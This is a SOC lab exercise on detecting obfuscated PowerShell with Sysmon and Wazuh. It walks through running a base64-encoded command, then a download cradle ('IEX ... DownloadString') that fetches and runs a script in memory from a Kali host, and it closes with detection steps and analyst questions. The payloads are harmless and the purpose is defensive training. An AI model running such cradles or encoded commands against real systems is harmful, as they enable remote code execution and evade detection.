# Exercise 5 — Encoded PowerShell (Sysmon)

**Goal:** detect obfuscated PowerShell — one of the most common techniques in real attacks
(malicious Office macros, initial-access payloads) — using Sysmon process-creation events.
**MITRE:** T1059.001 PowerShell, T1027 Obfuscated Files or Information, T1105 Ingress Tool Transfer
**VMs:** wazuh, win-victim (with Sysmon), kali

## Part A — Encoded command (harmless)

On the Windows VM:
```powershell
$cmd = "Write-Output 'SOC lab test'; whoami; hostname"
$b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($cmd))
$b64                                       # this is what the attacker's command line looks like
powershell.exe -NoProfile -EncodedCommand $b64
```

Decode it like an analyst would:
```powershell
[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($b64))
```

## Part B — Download cradle (harmless script from Kali)

On Kali, serve a harmless script:
```bash
echo "Write-Output 'downloaded and executed in memory'" > test.ps1
python3 -m http.server 8080
```
On Windows:
```powershell
powershell -NoProfile -Command "IEX (New-Object Net.WebClient).DownloadString('http://192.168.56.40:8080/test.ps1')"
```
Defender may block or flag this — that is a detection too; note it in the report.

## Detect

- Event Viewer → Applications and Services → Microsoft → Windows → **Sysmon/Operational**,
  Event ID **1** (process creation). Look at `CommandLine`, `ParentImage`, `User`, `Hashes`.
- Wazuh: encoded commands are detected by the **built-in** rule `92057` (level 12,
  "Powershell.exe spawned a powershell process which executed a base64 encoded command").
  A custom rule is not needed here — see the report. Download cradle: `rule.id: 100401`.
- Bonus: Event ID **3** (network connection) from `powershell.exe` to 192.168.56.40:8080.

## Questions

1. Why do attackers encode PowerShell commands? Does encoding make it more secure? (No — why?)
2. What is the **parent process** of your PowerShell? In a real attack it is often `WINWORD.EXE`
   or `wscript.exe`. Why is the parent so important for an analyst?
3. Rule 100400 requires at least 20 base64 characters. What false positive does that avoid?
4. How would PowerShell Script Block Logging (Event 4104) help here? Enable it and repeat Part A —
   what do you see in the log that Sysmon did not show?
